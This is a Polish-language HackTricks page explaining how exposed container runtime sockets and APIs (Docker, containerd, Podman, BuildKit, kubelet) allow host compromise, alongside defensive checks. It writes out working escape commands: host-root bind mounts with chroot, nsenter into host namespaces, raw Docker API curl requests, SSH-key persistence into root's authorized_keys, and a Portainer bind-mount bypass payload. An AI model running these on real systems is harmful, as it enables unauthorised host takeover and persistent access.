# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Udostępnianie interfejsu API środowiska uruchomieniowego i demona

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Wiele rzeczywistych przypadków przejęcia kontenera wcale nie zaczyna się od ucieczki z przestrzeni nazw. Zaczynają się od uzyskania dostępu do płaszczyzny sterowania środowiskiem uruchomieniowym. Jeśli obciążenie może komunikować się z `dockerd`, `containerd`, CRI-O, Podmanem lub kubeletem za pośrednictwem zamontowanego gniazda Unix albo udostępnionego nasłuchującego portu TCP, atakujący może być w stanie zażądać utworzenia nowego kontenera z większymi uprawnieniami, zamontować system plików hosta, dołączyć do przestrzeni nazw hosta lub pobrać poufne informacje o węźle. W takich przypadkach interfejs API środowiska uruchomieniowego stanowi rzeczywistą granicę bezpieczeństwa, a jego naruszenie jest w praktyce niemal równoznaczne z przejęciem hosta.

Dlatego narażenie gniazd środowiska uruchomieniowego należy opisywać osobno od zabezpieczeń jądra. Kontener ze standardowymi ustawieniami seccomp, uprawnieniami i ochroną MAC może nadal być o jedno wywołanie API od przejęcia hosta, jeśli zamontowano w nim `/var/run/docker.sock` lub `/run/containerd/containerd.sock`. Izolacja jądra bieżącego kontenera może działać dokładnie zgodnie z założeniami, podczas gdy płaszczyzna zarządzania środowiskiem uruchomieniowym pozostaje całkowicie odsłonięta.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Modele dostępu do demonów

Docker Engine tradycyjnie udostępnia swój uprzywilejowany interfejs API przez lokalne gniazdo Unix `unix:///var/run/docker.sock`. Historycznie był on również udostępniany zdalnie przez nasłuchujące porty TCP, takie jak `tcp://0.0.0.0:2375`, lub przez chroniony protokołem TLS port nasłuchujący `2376`. Zdalne udostępnienie demona bez silnego TLS i uwierzytelniania klienta w praktyce zmienia interfejs API Dockera w zdalny interfejs z uprawnieniami roota.

containerd, CRI-O, Podman i kubelet udostępniają podobne powierzchnie o dużym wpływie. Nazwy i procedury działania są różne, ale zasada pozostaje taka sama. Jeśli interfejs pozwala wywołującemu tworzyć obciążenia, montować ścieżki hosta, pobierać dane uwierzytelniające lub modyfikować działające kontenery, jest uprzywilejowanym kanałem zarządzania i należy go tak traktować.

Internetowy interfejs zarządzania kontenerami może udostępniać tę samą granicę, nie zapewniając lokalnemu kontu bezpośredniego dostępu do gniazda. Na przykład [w zgłoszeniu Portainer nr 493](https://github.com/portainer/portainer/issues/493) opisano możliwość zresetowania hasła administratora bez uwierzytelniania w starszej wersji 1.11.1. Traktuj lokalnie dostępny interfejs użytkownika wyłącznie jako wskazówkę do dalszej analizy: sprawdź zainstalowaną wersję i sposób uwierzytelniania, faktyczny zakres uprawnień administratora oraz to, czy zarządzany przez niego punkt końcowy może tworzyć kontenery z zapisywalnym montowaniem katalogu hosta. [Portainer informuje](https://docs.portainer.io/admin/environments/add/docker/socket), że zarządzanie oparte na gnieździe wymaga dostępu do gniazda Dockera; punkt końcowy działający bez roota lub z ograniczeniami zmienia wpływ na hosta. Nie wyciągaj wniosków o luce w uwierzytelnianiu ani dostępie do roota na hoście wyłącznie na podstawie nazwy procesu, portu lub ciągu wersji.

Typowe lokalne ścieżki, które warto sprawdzić:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Starsze lub bardziej wyspecjalizowane stosy mogą również udostępniać punkty końcowe, takie jak `dockershim.sock`, `frakti.sock` lub `rktlet.sock`. We współczesnych środowiskach spotyka się je rzadziej, ale w razie ich wykrycia należy zachować taką samą ostrożność, ponieważ są to powierzchnie kontroli środowiska uruchomieniowego, a nie zwykłe gniazda aplikacji.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Zweryfikuj równoważne formy montowania interfejsu API Dockera na serwerze proxy zarządzania

Interfejs zarządzania może zezwalać na tworzenie kontenerów, a jednocześnie blokować montowania bind hosta. Zarówno ciągi `HostConfig.Binds`, jak i obiekty `HostConfig.Mounts` mogą żądać montowań bind za pośrednictwem API Dockera. Proxy Portainera do tworzenia kontenerów sprawdzało `Binds`, ale pomijało wpisy `Mounts` z `Type: "bind"`. Uwierzytelniony użytkownik niebędący administratorem, mający uprawnienia do tworzenia kontenerów, mógł użyć alternatywnego pola pomimo ograniczenia dotyczącego montowań bind.<sup>[[3]](#references)[[4]](#references)</sup> Odpowiedni fragment treści żądania:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Jeśli podatne proxy zaakceptuje żądanie, demon zamontuje źródło z własnymi uprawnieniami; montowanie z prawem zapisu może udostępnić kontenerowi pliki hosta. Jest to luka w autoryzacji proxy, a nie nieuwierzytelniony dostęp do demona Dockera. Oceniając ograniczenia proxy dotyczące montowań bind, sprawdź obie formy API.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Bezpieczny zdalny dostęp

Jeśli demon musi być dostępny poza lokalnym gniazdem, połączenie należy zabezpieczyć za pomocą TLS, a najlepiej także uwierzytelniania wzajemnego, dzięki któremu demon weryfikuje klienta, a klient — demona. Dawny zwyczaj wystawiania demona Dockera przez zwykły HTTP dla wygody jest jednym z najgroźniejszych błędów w administracji kontenerami, ponieważ API oferuje wystarczające możliwości, by bezpośrednio tworzyć kontenery z podwyższonymi uprawnieniami.

Historyczny schemat konfiguracji Dockera wyglądał tak:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

W systemach opartych na systemd komunikacja z demonem może również korzystać z `fd://`, co oznacza, że proces dziedziczy wcześniej otwarte gniazdo od systemd, zamiast samodzielnie bezpośrednio nasłuchiwać na porcie. Najważniejszy wniosek dotyczy nie dokładnej składni, lecz konsekwencji dla bezpieczeństwa. Gdy tylko demon zaczyna nasłuchiwać poza lokalnym gniazdem o ściśle ograniczonych uprawnieniach, zabezpieczenie transportu i uwierzytelnianie klienta stają się obowiązkowe, a nie opcjonalnym wzmocnieniem zabezpieczeń.

## <span class="translation-source-anchor" id="abuse"></span>Nadużycie

Jeśli dostępne jest gniazdo środowiska uruchomieniowego, sprawdź, które to gniazdo, czy jest dostępny zgodny klient oraz czy możliwy jest dostęp przez surowy HTTP lub gRPC:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Te polecenia są przydatne, ponieważ pozwalają odróżnić nieaktywną ścieżkę, zamontowane, lecz niedostępne gniazdo oraz działające API z podwyższonymi uprawnieniami. Jeśli klient zadziała, kolejne pytanie brzmi: czy API może uruchomić nowy kontener z montowaniem bind hosta lub współdzieleniem przestrzeni nazw hosta.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Gdy nie zainstalowano klienta

Brak programów `docker`, `podman` lub innego przyjaznego interfejsu CLI nie oznacza, że gniazdo jest bezpieczne. Docker Engine komunikuje się przez HTTP za pośrednictwem gniazda Unix, a Podman udostępnia zarówno API zgodne z Dockerem, jak i natywne API Libpod za pomocą `podman system service`. Oznacza to, że do sterowania demonem może wystarczyć nawet minimalne środowisko zawierające tylko `curl`:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

W przypadku wykonywania kodu PHP ograniczonego przez `open_basedir`, [połączenia z gniazdami Unix stanowią odrębną ścieżkę](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), jeśli proces PHP ma uprawnienia systemu operacyjnego do nawiązania połączenia.

Ma to znaczenie podczas działań po uzyskaniu dostępu, ponieważ obrońcy czasem usuwają standardowe pliki binarne klientów, ale pozostawiają zamontowane gniazdo zarządzania. Na hostach z Podmanem pamiętaj, że ścieżka o dużym znaczeniu różni się w zależności od tego, czy wdrożenie działa z uprawnieniami roota, czy bez nich: `unix:///run/podman/podman.sock` dla usług działających z uprawnieniami roota oraz `unix://$XDG_RUNTIME_DIR/podman/podman.sock` dla usług działających bez tych uprawnień.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Pełny przykład: od gniazda Dockera do uprawnień roota na hoście

Jeśli gniazdo `docker.sock` jest dostępne, klasyczna droga ucieczki polega na uruchomieniu nowego kontenera, który montuje główny system plików hosta, a następnie wykonaniu w nim `chroot`:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Zapewnia to bezpośrednie wykonywanie poleceń z uprawnieniami roota na hoście za pośrednictwem demona Dockera. Skutki nie ograniczają się do odczytu plików. Po wejściu do nowego kontenera atakujący może modyfikować pliki hosta, wykradać dane uwierzytelniające, zapewniać sobie trwały dostęp lub uruchamiać kolejne obciążenia z podwyższonymi uprawnieniami.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Pełny przykład: od gniazda Dockera do przestrzeni nazw hosta

Jeśli atakujący woli wejść do przestrzeni nazw zamiast uzyskać wyłącznie dostęp do systemu plików:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Ta metoda zapewnia dostęp do hosta przez zlecenie środowisku uruchomieniowemu utworzenia nowego kontenera z jawnym udostępnieniem przestrzeni nazw hosta, zamiast wykorzystywać bieżący kontener.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Schemat utrzymania dostępu przez gniazdo Dockera

Kontrola nad środowiskiem uruchomieniowym może służyć również do utrzymania dostępu, a nie tylko do jednorazowego uruchomienia powłoki. Ogólny schemat polega na utworzeniu kontenera pomocniczego z podmontowanym systemem plików hosta, zapisaniu w nim materiału zapewniającego autoryzowany dostęp lub skryptu uruchamianego przy starcie, a następnie sprawdzeniu, czy host z niego korzysta.

Przykładowy schemat:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

W zależności od tego, co operator chce wykazać, tę samą metodę można zastosować do jednostek systemd, fragmentów zadań cron, plików startowych aplikacji lub kluczy SSH. Istotne jest to, że trwała zmiana jest wprowadzana za pośrednictwem uprawnień demona środowiska uruchomieniowego do systemu plików hosta, a nie dzięki dodatkowym uprawnieniom w pierwotnym kontenerze.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Użycie surowego interfejsu API Dockera do przejęcia kontroli

Gdy brakuje klienta CLI Dockera, ten sam schemat wykorzystujący kontener pomocniczy z podmontowanym systemem plików hosta można zrealizować przez HTTP za pośrednictwem gniazda Unix. Ogólny przebieg jest następujący: sprawdź API, utwórz kontener pomocniczy z podmontowaniem hosta, uruchom go, utwórz instancję exec i uruchom ją.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Ostatnie żądanie `/exec/<id>/start` zależy od zwróconego identyfikatora exec, ale kwestia bezpieczeństwa nie zależy od konkretnego sposobu obsługi JSON: sam dostęp do surowego API demona Dockera działającego z uprawnieniami roota wystarczy, by zażądać uruchomienia bardziej uprzywilejowanego kontenera pomocniczego.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Pełny przykład: gniazdo containerd

Podmontowane gniazdo `containerd` jest zwykle równie niebezpieczne:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Jeśli dostępny jest klient bardziej podobny do Dockera, `nerdctl` może być wygodniejszy niż `ctr`, ponieważ udostępnia znane flagi, takie jak `--privileged`, `--pid=host` i `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Skutkiem jest ponownie przejęcie hosta. Nawet jeśli brakuje narzędzi specyficznych dla Dockera, inny interfejs API środowiska uruchomieniowego może zapewniać taką samą władzę administracyjną. W węzłach Kubernetes narzędzie `crictl` może również wystarczyć do rozpoznania i interakcji z kontenerami, ponieważ komunikuje się bezpośrednio z punktem końcowym CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Gniazdo BuildKit

Łatwo przeoczyć `buildkitd`, bo często uważa się go za „zwykłe zaplecze do kompilacji”, ale demon ten nadal jest uprzywilejowaną płaszczyzną kontroli. Dostępne gniazdo `buildkitd.sock` może umożliwić atakującemu uruchamianie dowolnych etapów kompilacji, sprawdzanie możliwości procesu roboczego i korzystanie z lokalnych kontekstów w przejętym środowisku, a także żądanie niebezpiecznych uprawnień, takich jak `network.host` lub `security.insecure`, jeśli konfiguracja demona na to pozwala.

Przydatne działania na początek:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Jeśli demon przyjmuje żądania kompilacji, sprawdź, czy dostępne są niebezpieczne uprawnienia:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Dokładne skutki zależą od konfiguracji demona, ale usługa BuildKit działająca z uprawnieniami roota i zezwalająca na nieograniczone uprawnienia nie jest nieszkodliwym udogodnieniem dla programistów. Traktuj ją jako kolejną cenną powierzchnię administracyjną, zwłaszcza w środowiskach CI i współdzielonych węzłach kompilacji.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet API przez TCP

Kubelet nie jest środowiskiem uruchomieniowym kontenerów, ale nadal stanowi część płaszczyzny zarządzania węzłem i często uwzględnia się go w analizie granic zaufania. Jeśli port zabezpieczony kubeleta `10250` jest osiągalny z obciążenia roboczego lub ujawniono dane uwierzytelniające węzła, pliki kubeconfig albo uprawnienia proxy, atakujący może wyliczać pody, pobierać dzienniki, lub wykonywać polecenia w kontenerach działających lokalnie na węźle, nie przechodząc przy tym przez ścieżkę admission serwera API Kubernetes.

Zacznij od prostego rozpoznania:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Jeśli kubelet lub ścieżka proxy serwera API autoryzuje `exec`, klient obsługujący WebSocket może wykorzystać to do wykonania kodu w innych kontenerach na węźle. Dlatego też uprawnienie `nodes/proxy` z samym `get` jest groźniejsze, niż się wydaje: żądanie nadal może dotrzeć do punktów końcowych kubeleta wykonujących polecenia, a te bezpośrednie interakcje z kubeletem nie pojawiają się w standardowych dziennikach audytu Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontrole

Celem tych kontroli jest ustalenie, czy kontener może uzyskać dostęp do jakiejkolwiek płaszczyzny zarządzania, która powinna pozostać poza granicą zaufania.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Na co warto zwrócić uwagę:

- Podmontowane gniazdo środowiska uruchomieniowego to zwykle bezpośrednie uprawnienia administracyjne, a nie jedynie ujawnienie informacji.
- Nasłuch TCP na porcie `2375` bez TLS należy traktować jako sytuację umożliwiającą zdalne przejęcie systemu.
- Zmienne środowiskowe, takie jak `DOCKER_HOST`, często wskazują, że obciążenie robocze zaprojektowano z myślą o komunikacji ze środowiskiem uruchomieniowym hosta.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Domyślne ustawienia środowiska uruchomieniowego

| Środowisko uruchomieniowe / platforma | Stan domyślny | Domyślne działanie | Typowe ręczne osłabianie zabezpieczeń |
| --- | --- | --- | --- |
| Docker Engine | Domyślnie lokalne gniazdo Unix | `dockerd` nasłuchuje na lokalnym gnieździe, a demon zwykle działa z uprawnieniami roota | montowanie `/var/run/docker.sock`, udostępnianie `tcp://...:2375`, słabe lub brakujące TLS na porcie `2376` |
| Podman | Domyślnie CLI bez demona | Do zwykłego użytku lokalnego nie jest wymagany długotrwale działający demon z uprawnieniami; gniazda API mogą być jednak udostępniane, gdy włączona jest usługa `podman system service` | udostępnianie `podman.sock`, szeroki zakres działania usługi, używanie API z uprawnieniami roota |
| containerd | Lokalne gniazdo z uprawnieniami | Administracyjne API udostępniane przez lokalne gniazdo i zwykle używane przez narzędzia wyższego poziomu | montowanie `containerd.sock`, szeroki dostęp przez `ctr` lub `nerdctl`, udostępnianie uprzywilejowanych przestrzeni nazw |
| CRI-O | Lokalne gniazdo z uprawnieniami | Punkt końcowy CRI jest przeznaczony dla zaufanych komponentów lokalnych dla węzła | montowanie `crio.sock`, udostępnianie punktu końcowego CRI niezaufanym obciążeniom |
| Kubernetes kubelet | Lokalne dla węzła API zarządzania | Kubelet nie powinien być szeroko dostępny z podów; zależnie od konfiguracji uwierzytelniania i autoryzacji dostęp może ujawniać stan podów, dane uwierzytelniające i funkcje wykonywania | montowanie gniazd lub certyfikatów kubeleta, słabe uwierzytelnianie kubeleta, sieć hosta wraz z dostępnym punktem końcowym kubeleta |



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [wykorzystanie luk w gnieździe containerd, część 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Zagrożenia związane z obejściem zabezpieczeń serwera API Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Komunikat bezpieczeństwa Portainer — obejście ograniczeń montowania powiązań przez HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist — bezpieczeństwo wirtualizacji: przypadki ransomware dotyczące ESXi i Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
